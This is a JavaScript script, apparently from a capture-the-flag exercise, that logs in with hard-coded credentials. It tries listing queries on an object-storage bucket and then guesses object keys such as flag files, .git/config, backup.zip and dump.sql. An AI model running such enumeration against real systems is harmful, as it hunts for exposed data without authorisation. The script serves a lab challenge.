import { req, login } from './cli.mjs';

const u = await login('u6677', 'Passw0rd!');
const sid = u.sid;

async function g(path, opts = {}) {
  const r = await req(path, { sid, ...opts });
  const code = (r.text.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1];
  const msg = (r.text.match(/<Message>([^<]*)<\/Message>/) || [, ''])[1];
  console.log(String(r.status).padEnd(4), '|', (code || '-').padEnd(16), '|', msg.slice(0, 60).padEnd(60), '|', path.slice(0, 110));
  if (r.text.length > 60 && !r.text.includes('<Error>')) console.log('     BODY:', r.text.slice(0, 800));
  return r;
}

console.log('=== list / prefix attempts ===');
const paths = [
  '/cos/blog-assets-1250000000',
  '/cos/blog-assets-1250000000/',
  '/cos/blog-assets-1250000000?prefix=',
  '/cos/blog-assets-1250000000/?prefix=',
  '/cos/blog-assets-1250000000?list-type=2',
  '/cos/blog-assets-1250000000/?list-type=2&prefix=flag',
  '/cos/blog-assets-1250000000?prefix=flag',
  '/cos/blog-assets-1250000000?prefix=flag-part2',
  '/cos/blog-assets-1250000000?max-keys=1000',
  '/cos/blog-assets-1250000000/flag-part2.txt?x-id=GetObject',
];
for (const p of paths) await g(p);

console.log('\n=== key existence oracle sweep (guess names) ===');
const keys = [
  'flag-part2.txt', 'flag-part1.txt', 'flag.txt', 'FLAG-part2.txt', 'flag-part2.TXT',
  'flag_part2.txt', 'flagpart2.txt', 'flag-part2', 'flag2.txt', 'flag_part2',
  'flag-part2.txt.bak', 'flag-part2.txt%20', 'blog-assets/flag-part2.txt',
  'assets/flag-part2.txt', 'images/flag-part2.txt', 'static/flag-part2.txt',
  'public/flag-part2.txt', 'uploads/flag-part2.txt', 'secret/flag-part2.txt',
  'flag/part2.txt', 'part2.txt', 'part1.txt', 'part3.txt',
  'flag-part3.txt', 'flag-1.txt', 'flag-2.txt', 'flag_part1.txt',
  '.git/config', 'index.html', 'README.md', 'readme.txt', 'config.json',
  'admin.txt', 'backup.zip', 'dump.sql', 'db.sqlite',
];
for (const k of keys) await g('/cos/blog-assets-1250000000/' + k);
